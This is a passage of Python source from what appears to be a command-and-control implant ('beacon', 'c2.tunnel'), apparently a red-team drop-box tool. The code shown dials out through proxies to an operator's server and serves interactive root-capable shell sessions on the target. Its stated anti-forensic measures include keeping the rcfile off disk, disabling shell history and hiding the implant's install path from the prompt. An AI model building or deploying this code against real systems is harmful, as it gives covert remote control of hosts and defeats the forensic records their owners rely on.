    the easiest place in a program for a secret to end up. Raised outside
    the except block so the decoder's own error cannot ride along in the
    chain.
    """
    text = value.strip() if isinstance(value, str) else ""
    problem = None
    raw = b""
    if not text:
        problem = ("%s is required: it is %s, %d bytes base64-encoded"
                   % (field, what, _NOISE_KEY_LEN))
    else:
        try:
            # binascii.Error is a ValueError.
            raw = base64.b64decode(text, validate=True)
        except ValueError:
            problem = ("%s is not valid base64: it is %s, %d bytes "
                       "base64-encoded" % (field, what, _NOISE_KEY_LEN))
        else:
            if len(raw) != _NOISE_KEY_LEN:
                problem = ("%s decodes to %d bytes: it is %s, and that is "
                           "exactly %d bytes"
                           % (field, len(raw), what, _NOISE_KEY_LEN))
    if problem:
        raise ValueError(problem)
    return raw


def tunnel_config_problem(config) -> Optional[str]:
    """Why this config cannot run a tunnel endpoint, or None.

    The shape of `beacon_key_problem`: a string naming what is wrong, or
    None. Asked where the config is loaded, so a build whose tunnel block
    is half-filled stops with a reason instead of retrying a connection it
    can never make.

    A tunnel that is absent or disabled is not a problem. Most builds have
    no tunnel, and demanding a PSK of those would break them.
    """
    c2 = config.get("c2") if isinstance(config, dict) else None
    tunnel = c2.get("tunnel") if isinstance(c2, dict) else None
    if not isinstance(tunnel, dict) or not tunnel.get("enabled"):
        return None
    server = tunnel.get("server")
    if not isinstance(server, str) or not server.strip():
        return ("c2.tunnel.server is required: it is the host the endpoint "
                "dials out to, written as the target's network can reach it")
    identity = tunnel.get("identity")
    if not isinstance(identity, str) or not identity.strip():
        return ("c2.tunnel.identity is required: it is the build this PSK "
                "belongs to, and the server refuses a HELLO that claims "
                "another one")
    port = tunnel.get("port")
    if (isinstance(port, bool) or not isinstance(port, int)
            or not 1 <= port <= 0xFFFF):
        return ("c2.tunnel.port must be a port between 1 and 65535: it is "
                "the single port that serves the command channel and every "
                "relay, so that one CONNECT rule is enough to cross a proxy")
    try:
        _tunnel_key(tunnel.get("public_key"), "c2.tunnel.public_key",
                    "the tunnel server's static X25519 public key")
        _tunnel_key(tunnel.get("psk"), "c2.tunnel.psk",
                    "this build's pre-shared key")
    except ValueError as exc:
        return str(exc)
    return None


def tunnel_mode_problem(config) -> Optional[str]:
    """Why this config cannot be *run* as a tunnel endpoint, or None.

    The question `tunnel_config_problem` asks the other way round. That
    one answers None for a config with no tunnel, because most builds
    have none and demanding a PSK of those would break them. Here
    something has been asked to *be* the endpoint -- the child started by
    `Beacon._exec_tunnel`, or the parent about to start it -- so an
    absent, non-dict or disabled block is the problem rather than the
    ordinary case.

    One predicate for both ends on purpose. The parent refuses before it
    spawns, so the operator gets the diagnosis instead of a bare exit
    code; the child refuses in its bootstrap, because a build can be
    launched by hand or by a systemd unit with no parent to have checked.
    Two spellings of the same rule would be the parent and the child
    disagreeing about whether a build has a tunnel.
    """
    c2 = config.get("c2") if isinstance(config, dict) else None
    tunnel = c2.get("tunnel") if isinstance(c2, dict) else None
    if not isinstance(tunnel, dict) or not tunnel.get("enabled"):
        return ("this build carries no enabled c2.tunnel block: there is "
                "no server, port, public_key or psk to dial with, so it "
                "cannot run the tunnel endpoint. Generate the build with "
                "the tunnel enabled.")
    return tunnel_config_problem(config)


# ── A PTY session ──
#
# The second kind of session this endpoint carries. A relay has a target
# socket; a shell session has the master side of a pseudo-terminal, and
# everything else -- the outward dial, the token claim, the Noise framing,
# the two-direction pump -- is the relay's.

# At most four at a time on one endpoint. Each one costs a process, two
# threads and three descriptors, and the host at the far end of this is a
# Pi: the beacon already treats a thread it cannot get as a condition
# rather than a crash, and a cap is the same thought one step earlier.
# The front at the operator's end caps itself at four as well; this is the
# end that enforces it, because this is the end that spends the resources.
_SHELL_MAX_SESSIONS = 4

# How long the shell's process group is given to go on SIGHUP before it
# is killed. A session whose stream has gone has nothing left to
# negotiate with, and an interactive shell exits on a hangup in
# milliseconds; this bounds the one case where something in the group is
# wedged in a syscall.
_SHELL_TERM_GRACE = 2.0

# How long the output direction blocks before it looks at the flag that
# says the session is over.
#
# The one place this file polls. A socket is unparked by shutting it
# down, which is what `_bridge` relies on in both directions; a PTY
# master has no such call, and closing a descriptor another thread is
# parked in a read on is how that number gets reused underneath it. So
# the direction that reads a descriptor rather than a socket waits in
# `select` instead. No byte ever waits for this: `select` returns the
# instant one arrives, and this bounds only how long a teardown takes to
# be noticed.
_SHELL_POLL = 0.2

# The terminal a session claims to be, where it starts, and the two
# shells it will run. `/` and not the install directory: a prompt that
# names where the implant lives is a free finding for whoever is reading
# over the operator's shoulder.
_SHELL_TERM = "xterm-256color"
_SHELL_CWD = "/"
_SHELL_BASH = "/bin/bash"
_SHELL_SH = "/bin/sh"
_SHELL_ZSH = "/bin/zsh"
_DEV_FD = "/dev/fd"

# The names, not the paths, of the login shells a session will run: a
# passwd entry says `/usr/local/bin/bash` as readily as `/bin/bash`
# (Homebrew, Arch, NixOS, a usrmerge `chsh`), and it is the program that
# is wanted, wherever the host keeps it. Derived from the default paths
# so that the two cannot name different shells.
_LOGIN_SHELLS = (os.path.basename(_SHELL_BASH), os.path.basename(_SHELL_ZSH))

# Where `setsid(1)` is, and why the shell is started through it.
#
# A terminal is only half a terminal until it is some session's
# *controlling* terminal. Without that, the line discipline has no
# foreground process group to signal, so `^C` and `^Z` are swallowed and
# the shell runs with job control off -- which would mean an operator
# could start a capture through this session and then have no way to stop
# it, and stopping one is a good part of why the session exists.
#
# Acquiring it has to happen in the child, between `fork` and `exec`:
# `setsid()` and then `TIOCSCTTY` on the slave. Doing that in Python --
# a `preexec_fn`, or `pty.fork`'s `login_tty` -- means running an
# interpreter in the child of a fork in a process holding this many
# threads and locks, which is the documented way to deadlock a child
# before it ever reaches `exec`. `setsid -c` does exactly those two
# calls in a few lines of C instead, and it does not fork when it is not
# already a process-group leader -- which this child never is -- so it
# `exec`s the shell in place. The pid `Popen` returns is therefore the
# session leader and the group id, which is what `killpg` needs, and
# `ps` shows the shell rather than the wrapper.
#
# `-c` is util-linux 2.21 and later, which is everything current. Where
# there is no `setsid` at all -- macOS has none -- the session falls back
# to `Popen(start_new_session=True)`, which gives the child its own
# session and no controlling terminal, and says so in the log.
_SETSID_PATHS = ("/usr/bin/setsid", "/bin/setsid")

# The rcfile a bash session is started on, held in a pipe and never
# written anywhere.
#
# `bash -i` has to read `/etc/bash.bashrc` and `~/.bashrc`, because
# completion for the tools on the target is the whole reason for using
# the target's own shell. Those are also the files most likely to set
# `HISTFILE` on Debian and ParrotOS, so `HISTFILE` in the environment
# would be undone by the very files that have to run. Hence the order
# here: source them, then unset it, then turn history off for the
# session. What this construction holds is exactly that -- no history
# file on the target unless something re-enables one *after* rc
# processing -- and the documentation claims no more than that.
#
# The loader in the middle is there because those two files are *not*
# where `bash-completion` comes from, however reasonable that sounds.
# Measured on Debian 13 with bash-completion 2.16: the direct source in
# `/etc/bash.bashrc` is commented out, the package installs itself
# through `/etc/profile.d/bash_completion.sh`, and only a **login** shell
# reads `/etc/profile`. A real interactive ssh session therefore has flag
# completion and a session here did not -- which left this feature
# offering what a line-mode REPL would have, the thing the design
# rejected it for. Only the loader is read, not the rest of `profile.d`:
# a banner or a locale change from some other script would land in the
# operator's first screen and in the transcript.
#
# Three candidate paths because distributions disagree, each tested for
# readability before it is read -- an unguarded source would be an error
# message in every session on a host without the package -- and the whole
# thing skipped when `/etc/bash.bashrc` already did it.
#
# This file is handed to a bash that has a `/dev/fd` to read it from, and
# only to bash: the user's own login shell when that is a bash --
# `_guard_of` recognises it by basename, so `/opt/homebrew/bin/bash` gets
# it as `/bin/bash` does -- and the fallback bash where there is no login
# shell of theirs to run. A bash on a host with no `/dev/fd` is run as plain
# `-i` with `HISTFILE=/dev/null` in its environment and never sees the
# file, nor its colour; a login shell that is not bash, zsh in practice,
# never sees it either. For a bash login shell this is the stronger history
# guard, not the weaker one, and a prompt that says at a glance this is not
# a local session is as much wanted there as on the fallback.
#
# The colour lines sit above the operator's own files, and that order is
# the whole of their design. Bash with no configuration is monochrome with
# a bare prompt; but a default placed after `~/.bashrc` would overwrite
# the prompt and the colours the operator set up for themselves, and their
# settings are meant to win over anything this code chooses. The prompt
# names the host and the working directory in the interface's own red --
# `--red` in the page's palette, #ff1a1a -- so a glance tells this session
# from a local one.
#
# The prompt goes between the two files, not above both. `/etc/bash.bashrc`
# is the distribution's setting, not the operator's, and Debian and
# ParrotOS set `PS1` in it unconditionally: a prompt placed above it would
# be overwritten before anyone saw it, on the very hosts this is for.
# After it and before `~/.bashrc`, the distribution's prompt gives way to
# ours and the operator's own `.bashrc` still replaces ours. `CLICOLOR`
# and `LSCOLORS` stay at the top: they are for BSD and macOS `ls`, the
# system file does not set them, and they are only given a value when the
# environment has none. `LS_COLORS` is deliberately not mentioned at all:
# GNU `ls` reads it from the environment the host already has, and which
# colours a host wants (`dircolors` and its database) is the host's
# business, not something to guess at here.
_SHELL_RCFILE = ('export CLICOLOR="${CLICOLOR:-1}"\n'
                 'export LSCOLORS="${LSCOLORS:-ExFxCxDxBxegedabagacad}"\n'
                 '[ -f /etc/bash.bashrc ] && . /etc/bash.bashrc\n'
                 'declare -F _completion_loader >/dev/null 2>&1 ||'
                 ' for _rc_bc in /etc/profile.d/bash_completion.sh'
                 ' /usr/share/bash-completion/bash_completion'
                 ' /etc/bash_completion; do\n'
                 '  [ -r "$_rc_bc" ] && { . "$_rc_bc"; break; }\n'
                 'done\n'
                 'unset _rc_bc\n'
                 + r"PS1='\[\e[38;2;255;26;26m\]\h:\w\$\[\e[0m\] '" + '\n'
                 '[ -f "$HOME/.bashrc" ] && . "$HOME/.bashrc"\n'
                 'unset HISTFILE\n'
                 'set +o history\n')


def _shell_modules():
    """The POSIX modules a PTY session needs, imported on the way in.

    Lazily, and in one place. `pty`, `fcntl` and `termios` do not exist
    on Windows and this file has to stay importable there -- a beacon on
    a Windows host has everything else to do -- so the import is here
    rather than at the top, and a host that cannot satisfy it refuses the
    session in plain text on the stream instead of failing opaquely.
    `select` and `signal` ride along because they are used only on this
    same POSIX path: `signal.SIGHUP` and `os.killpg` have no meaning
    without it.

    It is also the one seam a test can replace to produce such a host,
    which is not a condition a test can otherwise arrange.
    """
    import fcntl
    import pty
    import select
    import signal
    import termios
    return pty, fcntl, termios, select, signal


def _shell_executable(path: str) -> bool:
    """Whether `path` is something this process can execute.

    A function of its own for the same reason `_dial_target` is one: a
    host without bash is not a condition a test can arrange, and what is
    worth testing is the choice made from this answer rather than
    `os.access` itself.
    """
    return os.access(path, os.X_OK)


def _login_shell() -> str:
    """The effective user's login shell if it is one this can drive, else "".

    The passwd entry and not `$SHELL`: under the shipped
    `services/raccoon-beacon.service` the environment is the service
    manager's, so `$SHELL` there is nobody's choice, and a test pins that
    this function never reads it. The unit runs as root, which makes "the
    login shell" root's -- on most Linux hosts `/bin/bash`, so the
    behaviour is unchanged there. What this helps is the operator's own
    machine, which is the device the feature is for: their prompt,
    colours and completion live in the rc files of the shell they chose,
    and a different shell never reads them.

    Only bash and zsh are answered, by basename. bash is the shell the
    rcfile construction is written and tested for. zsh is run as plain
    `zsh -i`, which is what it was seen to do in one unpinned run of this
    file on macOS; no test drives a zsh session. fish and tcsh take
    neither `--rcfile` nor bash's `-i` semantics, and an untested flag
    costs a session that dies on the spot.

    The entry must be an absolute path to a regular file that can be
    executed. `os.access` says yes for a directory, and for a relative
    name it resolves against this process's working directory while
    `Popen` searches `PATH`, so either would be a probe about something
    other than what runs, and a session that exits instantly. The
    effective uid, as in `_process_user`, because that is the one a
    session would run with. `""` on any failure, a shell that is not
    there, or one not driven: the caller has a preference of its own, and
    a lookup that fails must cost the choice and never the whole
    connection.
    """
    try:
        if platform.system() == "Windows":
            return ""
        import pwd
        shell = pwd.getpwuid(os.geteuid()).pw_shell
        if (os.path.isabs(shell) and os.path.isfile(shell)
                and os.path.basename(shell) in _LOGIN_SHELLS
                and _shell_executable(shell)):
            return shell
        return ""
    except Exception:
        return ""


def _shell_program() -> str:
    """The shell a session runs: the login shell, else bash, else `/bin/sh`.

    The user's own login shell first when it is bash or zsh, because the
    point of the session is that the prompt, colours and completion are
    theirs, and those live in the rc files of the shell they chose.

    Otherwise bash where there is one, because the point of the session
    is the host's own line editing and completion, and `bash-completion`
    is what knows `nmap`'s flags. `/bin/sh` is the floor every POSIX host
    has: a session without completion still beats one command per
    check-in.
    """
    return (_login_shell()
            or (_SHELL_BASH if _shell_executable(_SHELL_BASH)
                else _SHELL_SH))


def _setsid_program() -> str:
    """`setsid(1)`'s path, or `""` where the host has none.

    Probed rather than assumed, the way the shell is, because it is the
    same question about a host and the answer picks between two
    documented paths -- see `_SETSID_PATHS` for which and why.
    """
    for path in _SETSID_PATHS:
        if _shell_executable(path):
            return path
    return ""


def _shell_rcfile_fd() -> int:
    """The read end of a pipe holding `_SHELL_RCFILE`.

    Nothing reaches the target's disk: the rcfile is the contents of a
    pipe, which the child opens as `/dev/fd/<n>`. The text is a few
    dozen bytes, far inside a pipe's buffer, so the write completes
    before there is anybody to read it and the write end can be closed
    straight away -- no thread to hold it open, and no way for this to
    block on a reader that never arrives.

    The caller closes the descriptor returned once the child holds its
    own copy.
    """
    read_fd, write_fd = os.pipe()
    try:
        os.write(write_fd, _SHELL_RCFILE.encode("utf-8"))
    except OSError:
        _close_fd(read_fd)
        raise
    finally:
        _close_fd(write_fd)
    return read_fd


class _HistoryPipeError(OSError):
    """The pipe that carries the generated rcfile could not be made.

    What `_shell_invocation` raises, and the only thing `_serve_shell`
    reads as "history cannot be held off for this session".
    """


class _HistoryGuardChanged(Exception):
    """A session's history guard is not the one that was reported.

    `_hello` reports `_history_guard()` once, when the tunnel connects,
    because what reads it is a panel looking at an endpoint row rather
    than at a session. Half of that answer cannot go stale -- `/dev/fd`
    does not come and go under a running service -- and the other half
    can: `chsh`, or a bash removed or made non-executable, takes effect on
    the next session of an endpoint that has been connected for months.

    So the guard is remembered and checked again where a session is built,
    and this is what a disagreement raises rather than running the session
    under a claim nobody has rechecked. `_serve_shell` turns it into a
    refusal that shows both answers.

    Not `_HistoryPipeError` and not an `OSError`: nothing here failed, and
    that one's refusal reads an errno off the error to decide what to
    advise. Two causes with two different things to do about them are two
    types, so that each `except` picks exactly one of them.
    """

    def __init__(self, reported: Tuple[str, str], now: Tuple[str, str]):
        Exception.__init__(
            self, "reported %r when the tunnel connected and would be %r "
                  "now" % (reported, now))
        self.reported = reported
        self.now = now


def _guard_of(program: str) -> Tuple[str, str]:
    """`_history_guard`'s answer for a shell already chosen.

    Separate so that `_shell_invocation` can ask about the program it is
    about to run and not about whatever the passwd entry says a moment
    later. Bash is recognised by basename, as `_login_shell` recognises
    it: the chooser accepts `/usr/local/bin/bash`, and a path comparison
    here would call that "not bash" and withhold the rcfile from it.
    """
    if os.path.basename(program) != os.path.basename(_SHELL_BASH):
        # An operator reads this on the page's first line, so it says what
        # cannot be done and not which flag is missing: only bash takes
        # `--rcfile`.
        return "weak", "%s cannot be given a startup file of ours" % program
    if not os.path.isdir(_DEV_FD):
        return "weak", ("this host has no %s to hand a pipe to bash on"
                        % _DEV_FD)
    return "off", ""


def _history_guard() -> Tuple[str, str]:
    """How history is held off in a session here: `(guard, why)`.

    `("off", "")` where the generated rcfile described at `_SHELL_RCFILE`
    is used: the shell is bash and the host has a `/dev/fd` to hand it a
    pipe on. Otherwise `("weak", reason)` and the session sets
    `HISTFILE=/dev/null` in the environment, which the user's own rc files
    run after and are free to undo.

    The two reasons differ in how long they hold. `/dev/fd` is the
    host's, and does not change under a running service. "Not bash" is
    the login shell's, and that can: `chsh`, or a bash removed or made
    non-executable, takes effect on the next session of a service that
    has run for months. So an answer given once is not good for ever, and
    a caller that reports it once has to notice when a session's guard no
    longer matches. The reason says which it was -- the shell, or the host
    -- because the operator can do something about one and not the other.
    A pipe that cannot be opened is not here: that is per attempt, and it
    refuses the session.
    """
    return _guard_of(_shell_program())


def _shell_invocation(cols: int, rows: int,
                      reported: Optional[Tuple[str, str]] = None
                      ) -> Tuple[list, dict, tuple]:
    """What to run for a PTY session: argv, environment, descriptors.

    The environment is this process's own plus the terminal the session
    is: `TERM`, because a session without one has no cursor keys and no
    completion display, and `COLUMNS`/`LINES`, because readline reads
    them before it has seen a window-size change.

    History is held off with the generated rcfile described at
    `_SHELL_RCFILE`. `_history_guard` says where that is not available --
    a shell that is not bash, or a host with no `/dev/fd` -- and there the
    session falls back to `HISTFILE=/dev/null` in the environment and logs
    that it took the weaker path, because the host's own rc files run
    after that and are free to set `HISTFILE` again. Of those two,
    `/dev/fd` is the host's and stable, and the shell is the login shell's
    and is not: see `_history_guard`.

    `reported` is the answer this endpoint has already told the server
    about -- `_history_guard()`'s pair, carried by its HELLO. Given one, a
    session whose answer is not it is not built at all:
    `_HistoryGuardChanged` is raised and the caller refuses, because a
    panel is showing the reported word and its reason to somebody. The
    pair and not the word: a login shell that went from zsh to fish is
    "weak" both times, and a panel that goes on saying that zsh takes no
    `--rcfile` over a fish session says something false. The comparison is
    here rather than at the caller so that it is about the program this
    chose, out of this one passwd lookup; a caller asking
    `_history_guard()` for itself would be the second lookup. `None` is a
    caller that has reported nothing and so has nothing to contradict.

    A pipe that cannot be opened is neither. It is a moment's shortage of
    descriptors on a host that otherwise would have held history off, and
    falling back would record the operator's commands while everything
    they were shown said it did not. It propagates as `_HistoryPipeError`,
    an `OSError`, and the caller refuses the session. A class of its own,
    so that any other `OSError` from here is not taken for this one.

    `--rcfile` comes before `-i`: bash 3.2 stops reading long options
    after the first short one and answers `--: invalid option`, which
    would be a session that exits instantly on macOS and runs on Linux.

    The third element is the descriptors the child needs; the caller
    closes every one of them once the child is spawned.
    """
    program = _shell_program()
    env = dict(os.environ)
    env["TERM"] = _SHELL_TERM
    env["COLUMNS"] = str(cols)
    env["LINES"] = str(rows)
    guard, weaker = _guard_of(program)
    if reported is not None and (guard, weaker) != reported:
        raise _HistoryGuardChanged(reported, (guard, weaker))
    if guard != "off":
        env["HISTFILE"] = os.devnull
        logger.info("tunnel: a shell session is holding history off with "
                    "HISTFILE=%s rather than a generated rcfile: %s",
                    os.devnull, weaker)
        return [program, "-i"], env, ()
    try:
        rc_fd = _shell_rcfile_fd()
    except OSError as exc:
        raise _HistoryPipeError(*exc.args) from exc
    return ([program, "--rcfile", "%s/%d" % (_DEV_FD, rc_fd), "-i"],
            env, (rc_fd,))


def _shell_geometry(value, default: int) -> int:
    """One terminal dimension from a message, inside `1..` the bound.

    Anything that is not an integer -- absent, a string, a float, `true`
    -- takes the default, and a number outside the bounds is clamped
    rather than refused: an operator on a 300-column terminal should get
    300 columns, and one whose client sent 99999 should get a session
    rather than an error. The bound is the codec's, shared with the front
    that asks for the session, because an `ioctl` is the wrong place to
    discover that the two ends disagree about what a terminal can be.
    """
    if isinstance(value, bool) or not isinstance(value, int):
        return default
    return max(1, min(SHELL_GEOMETRY_MAX, value))


def _write_all(fd: int, data: bytes, live, select_mod) -> bool:
    """Every byte of `data` to `fd`, or False once `live()` says stop.

    `sendall`'s loop, which a socket has and a descriptor does not --
    plus a readiness wait a socket would not need here, which is the
    other half of the asymmetry `_SHELL_POLL` describes.

    Writing to a PTY master fills the *slave's input queue*, and that
    queue is a few kilobytes that only the foreground command drains. A
    command that is not reading its stdin -- a capture, a `sleep` --
    leaves it full, so a blocking write of one pasted line would park
    this thread until that command happened to read, which may be never.
    It is also the thread that runs the session's teardown, so parking
    here would mean a dead stream whose child, master and threads were
    all still alive: exactly what must not outlive a session. Hence a
    non-blocking master (`_serve_shell` sets it), `select` for room, and
    `live()` on every pass, as the read direction does.

    False means the session ended mid-write, and the rest of `data` is
    dropped: the last keystrokes of a session that is already over.
    """
    view = memoryview(data)
    while view:
        if not live():
            return False
        if not select_mod.select([], [fd], [], _SHELL_POLL)[1]:
            continue
        try:
            view = view[os.write(fd, view):]
        except BlockingIOError:
            # Readiness is not a reservation: another pass.
            continue
    return True


def _close_fd(fd: int) -> None:
    """Drop a descriptor now, raising nothing. `_shut_socket` for an fd."""
    try:
        os.close(fd)
    except OSError as exc:
        logger.debug("tunnel: could not close descriptor %d: %s", fd, exc)


class _TunnelChannel(object):
    """The endpoint's command channel: its socket, Noise session and lock.

    Writes take the lock, and the lock covers `encrypt` as well as the
    bytes. Two threads write here -- the command loop answering a PING
    with a PONG, and the keep-alive thread sending one of its own -- and
    `write_frame`'s single `sendall` does not serialise them: it loops
    over partial sends and releases the GIL. The nonce `encrypt` advances
    has to be ordered with the frame it produced, so both are inside.
    """

    def __init__(self, sock: socket.socket, noise: NoiseSession):
        self.sock = sock
        self.noise = noise
        self.last_seen = time.monotonic()
        self.last_ping = self.last_seen
        self._write_lock = threading.Lock()
        # A lock of its own for the closed flag, held across nothing. The
        # write lock cannot serve: `send` holds that one across a blocking
        # `sendall`, and `close` has to be able to run then.
        self._state_lock = threading.Lock()
        self._closed = False

    def send(self, kind: int, body: dict) -> None:
        """One command message, under the lock that orders the nonce too."""
        with self._write_lock:
            if self._closed:
                raise OSError("this command channel is closed")
            write_frame(self.sock,
                        self.noise.encrypt(encode_message(kind, body)))

    def touch(self) -> None:
        self.last_seen = time.monotonic()

    @property
    def closed(self) -> bool:
        return self._closed

    def close(self) -> None:
        """Shut the channel down. Never waits on a write in flight."""
        with self._state_lock:
            if self._closed:
                return
            self._closed = True
        _shut_socket(self.sock)


def _process_user() -> Optional[str]:
    """The account a shell session spawned here would run as, or None.

    The panel warns an operator about the rights a session carries, and
    those are this process's: root when the endpoint came up from the
    service unit, some unprivileged account when a generated build was
    started by hand. Nothing on the team server can work that out, so the
    endpoint reports it the way it reports its own hostname.

    The effective uid rather than the real one, because that is the one a
    session spawned here would run with. `None` on any failure -- a HELLO
    that cannot be built costs the whole tunnel, and a missing name only
    costs the panel a sentence it already has a wording for.
    """
    try:
        if platform.system() != "Windows":
            import pwd
            return pwd.getpwuid(os.geteuid()).pw_name
        return os.environ.get("USERNAME") or None
    except Exception:
        return None


class TunnelEndpoint(object):
    """The far end of the tunnel: one command channel, one relay per request.

    `config` is a beacon config and the block read is `c2.tunnel`, which
    carries `server`, `port`, `public_key`, `psk`, `identity` and
    optionally `keepalive_seconds`, `connect_timeout_seconds`,
    `implant_id` and `allow_slow_crypto`. A config this class cannot run
    is a `ValueError` naming the field, from `tunnel_config_problem`.
    `implant_id` falls back to `_TUNNEL_IMPLANT_ENV`, which is how a
    beacon's child learns an id that did not exist when its block was
    written.
    `c2.proxy` is read too, and it is the same block the beacon's own
    transports use: one host has one way out.

    `run()` blocks until `stop()`, reconnecting on the beacon's backoff;
    `status()` is a row for an operator panel.

    `standalone` is keyword-only, and that is the interface rather than a
    style: it is the one argument here that changes what the endpoint
    *says about itself* rather than how it behaves, and the operator GUI
    crowns a row on it. `TunnelEndpoint(cfg, True)` reads as a flag about
    anything -- and would keep reading that way if an argument were ever
    added above it -- so a build could end up claiming to be the drop-box
    without the word appearing at the call site. By name it cannot.
    """

    def __init__(self, config: dict, *, standalone: bool = False):
        problem = tunnel_config_problem(config)
        if problem:
            raise ValueError(problem)
        c2 = config.get("c2") if isinstance(config, dict) else None
        tunnel = c2.get("tunnel") if isinstance(c2, dict) else None
        if not isinstance(tunnel, dict) or not tunnel.get("enabled"):
            raise ValueError(
                "c2.tunnel.enabled is not set: this config asks for no "
                "tunnel, and an endpoint with nothing to dial is not one")
        self.standalone = bool(standalone)
        self.server = tunnel["server"].strip()
        self.port = int(tunnel["port"])
        self.identity = tunnel["identity"].strip()
        self._public = _tunnel_key(tunnel.get("public_key"),
                                   "c2.tunnel.public_key",
                                   "the tunnel server's static X25519 "
                                   "public key")
        self._psk = _tunnel_key(tunnel.get("psk"), "c2.tunnel.psk",
                                "this build's pre-shared key")
        implant_id = tunnel.get("implant_id")
        implant_id = implant_id.strip() if isinstance(implant_id, str) else ""
        # The config wins; see `_TUNNEL_IMPLANT_ENV` for why there is a
        # second source at all. Blank is absent on both sides, so a config
        # that carries the key empty cannot shadow the variable the beacon
        # set.
        self.implant_id = (implant_id
                           or os.environ.get(_TUNNEL_IMPLANT_ENV, "").strip())
        self.keepalive_interval = _tunnel_seconds(
            tunnel.get("keepalive_seconds"), _DEFAULT_KEEPALIVE)
        # Three keep-alives missed before the server is declared gone,
        # which is the rule the server applies to this end: one lost PING
        # on a bad link should not cost a tunnel.
        self.idle_timeout = 3 * self.keepalive_interval
        self.connect_timeout = _tunnel_seconds(
            tunnel.get("connect_timeout_seconds"), _DEFAULT_CONNECT_TIMEOUT)
        self.allow_slow_crypto = bool(tunnel.get("allow_slow_crypto"))

        proxy = c2.get("proxy")
        proxy = proxy if isinstance(proxy, dict) else {}
        self.proxy_mode = str(proxy.get("mode") or "auto")
        self.proxy_url = str(proxy.get("url") or "")
        ntlm = proxy.get("ntlm")
        self._proxy_ntlm = ntlm if isinstance(ntlm, dict) else {}

        self._lock = threading.Lock()
        # Write-once: `run` never clears it. A `stop` that lands before
        # `run` -- including the whole window between a caller's
        # `thread.start()` and `run`'s first line, which is milliseconds
        # under load -- has to be the one that wins, and a flag `run`
        # could clear would erase it and leave the reconnect loop running
        # for ever. So one `TunnelEndpoint` is one `run`: the keep-alive
        # and both relay directions read this same event, and supporting
        # a restart would mean threading a generation number through all
        # of them for a caller nothing has asked for. Task 8 constructs a
        # fresh endpoint per child, which is the shape that wants.
        self._stop = threading.Event()
        self._channel = None        # type: Optional[_TunnelChannel]
        self._connected = False
        self._failures = 0
        # The way out that worked, so a relay does not re-walk the list.
        # `None` is a valid route -- direct -- so "not known yet" needs a
        # flag of its own rather than a sentinel value.
        self._route = None
        self._route_known = False
        self._discovered = None     # type: Optional[list]
        self._ntlm_relay = None     # type: Optional[_NtlmProxyRelay]
        # Every socket a relay holds, so `stop` can unpark a pump instead
        # of waiting for one to notice.
        self._relay_sockets = set()
        self._relay_threads = []    # type: list
        self._sessions = 0
        self._carried = 0
        # Shell sessions only, which `_sessions` cannot serve: that one
        # counts relays too, and the cap is on the ones that cost a
        # process and a PTY.
        self._shells = 0
        # The history guard, word and reason, that the last HELLO
        # reported, so that a session whose guard is no longer that one
        # can be refused rather than run while a panel states the old
        # answer. `None` until a HELLO has been built: nothing has been
        # claimed yet, so there is nothing to contradict.
        self._reported_history = None   # type: Optional[Tuple[str, str]]

    # ── lifecycle ──

    def run(self) -> None:
        """Hold a command channel open, reconnecting until `stop`. Blocks.

        Called once per instance: a `stop` is final, because the flag it
        sets is also what the keep-alive and both relay directions watch.

        Refuses to start on the pure-Python cipher unless told otherwise.
        Pure-Python AES-GCM moves roughly 50-200 KB/s, which is fine for
        the small messages the rest of this file sends and useless for a
        tunnel -- and "it is slow" would otherwise be diagnosed for hours
        as a network fault, because every other sign is of a working
        tunnel. The override exists because a tunnel at 100 KB/s still
        beats no tunnel when that is the decision an operator wants to
        make.
        """
        if _USE_PURE_PYTHON_AES and not self.allow_slow_crypto:
            raise RuntimeError(
                "this host has no libcrypto, so AES-256-GCM runs in pure "
                "Python at roughly 50-200 KB/s. That is enough for the "
                "beacon's own messages and not for a tunnel: every session "
                "would look like a slow network for as long as anybody "
                "cared to look. Install OpenSSL, or set "
                "c2.tunnel.allow_slow_crypto to run on the slow path "
                "deliberately.")
        if self._stop.is_set():
            # A `stop` that landed before this line, which is a caller
            # that changed its mind during thread start-up. It wins: the
            # flag is write-once and this returns without dialling.
            logger.info("tunnel: endpoint %r was stopped before it started",
                        self.identity)
            return
        logger.info("tunnel: endpoint %r dialling %s:%d, crypto %s",
                    self.identity, self.server, self.port,
                    self._crypto_path())
        while not self._stop.is_set():
            try:
                self._control_session()
            except (OSError, ValueError) as exc:
                # Everything a dead server, a proxy that stopped answering
                # or a refused handshake can cause arrives here, and the
                # answer to all of it is the same: wait, and dial again.
                logger.info("tunnel: the command channel to %s:%d did not "
                            "last: %s", self.server, self.port, exc)
            except Exception:
                # This loop is the whole endpoint: an exception that got
                # out would be a tunnel that silently stopped existing.
                logger.exception("tunnel: unexpected error on the command "
                                 "channel")
            self._failures += 1
            if self._stop.is_set():
                break
            self._retry_sleep()
        logger.info("tunnel: endpoint %r stopped", self.identity)

    def stop(self) -> None:
        """Stop reconnecting and drop everything. Safe before `run`, twice.

        Final, and before `run` as well as during it: the flag is never
        cleared, so a `stop` that arrives while a caller is still getting
        `run` onto a thread makes that `run` return without dialling,
        rather than being erased by it.

        Every socket is shut down rather than only closed: a pump parked
        in a read, or in a send that TCP backpressure has stopped, does
        not wake on a bare close on every platform, and this must not wait
        for one to notice on its own.
        """
        self._stop.set()
        with self._lock:
            channel = self._channel
            # Cleared here and not left to the command loop's own
            # unwinding: `stop` has just closed the channel, so a
            # `status` read immediately afterwards would otherwise report
            # an endpoint that is connected to a socket it no longer has.
            # The command loop clears it again on its way out, which is
            # idempotent.
            self._connected = False
            self._channel = None
            sockets = list(self._relay_sockets)
            threads = list(self._relay_threads)
            relay, self._ntlm_relay = self._ntlm_relay, None
            self._relay_sockets = set()
            self._relay_threads = []
        if channel is not None:
            channel.close()
        for sock in sockets:
            # Shut down and not closed: the relay thread that owns each of
            # these is the one that closes it.
            _shutdown_socket(sock)
        for thread in threads:
            thread.join(timeout=_TUNNEL_JOIN_TIMEOUT)
        if relay is not None:
            relay.stop()

    def status(self) -> dict:
        """One row's worth of what this endpoint is doing.

        `crypto` is read through the module rather than copied at
        construction, because it is what an operator checks when a tunnel
        is inexplicably slow and it has to be the truth now. `egress` is
        `None` until something has connected, because until then which way
        out works is not known rather than direct.

        `sessions` is what is open now and `carried` is everything since
        this endpoint started: the first drops back to zero when a relay
        closes, and a row that reported only that would tell an operator
        nothing had ever gone through an endpoint that had just carried a
        scan.
        """
        egress = self._egress()
        with self._lock:
            connected = self._connected
            sessions = self._sessions
            carried = self._carried
        return {
            "identity": self.identity,
            "server": self.server,
            "port": self.port,
